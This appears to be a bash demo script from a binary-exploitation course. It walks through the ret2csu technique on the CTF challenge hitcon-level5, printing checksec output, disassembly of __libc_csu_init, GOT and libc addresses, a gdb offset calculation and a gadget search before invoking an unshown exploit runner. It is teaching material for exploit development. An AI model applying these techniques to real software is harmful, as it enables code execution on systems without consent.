#!/usr/bin/env bash
source "$(dirname "${BASH_SOURCE[0]}")/common.sh"

DIR="$CH/medium/hitcon-level5"
cd "$DIR"
BIN="./level5_glibc223"

_title "7. 中级 ret2csu：hitcon-level5"

_cmd "checksec --file=./level5"
checksec --file="./level5" 2>&1
echo "实际运行时使用 level5_glibc223（绑定 glibc 2.23）"
_cmd "cat level5.c"
cat level5.c
_pause

_cmd "objdump -d -M intel $BIN | sed -n '/<__libc_csu_init>:/,/^$/p'"
objdump -d -M intel "$BIN" | sed -n '/<__libc_csu_init>:/,/^$/p'
_pause

_cmd "关键地址"
python - <<'PY'
from pwn import *

elf = ELF('./level5_glibc223', checksec=False)
libc = ELF('./libc-2.23.so', checksec=False)

print("write@got  =", hex(elf.got['write']))
print("read@got   =", hex(elf.got['read']))
print("main       =", hex(elf.symbols['main']))
print("bss        =", hex(elf.bss()))
print("csu_front  = 0x400600")
print("csu_end    = 0x40061a")
print("libc write =", hex(libc.symbols['write']))
print("libc execve =", hex(libc.symbols['execve']))
PY
_pause

_cmd "gdb：在 read@plt 处下断点，计算 rbp - rsi"
/usr/bin/gdb -nx -q -batch "$BIN" \
  -ex 'set pagination off' \
  -ex "b 'read@plt'" \
  -ex 'run' \
  -ex 'p/x $rbp' \
  -ex 'p/x $rsi' \
  -ex 'p/x $rbp - $rsi' 2>&1
_pause

_cmd "补充：程序里还有 pop rdi; ret"
ROPgadget --binary "$BIN" --only 'pop|ret' 2>/dev/null | grep 'pop rdi ; ret'
_pause

_run_exp "$DIR" 3
_pause
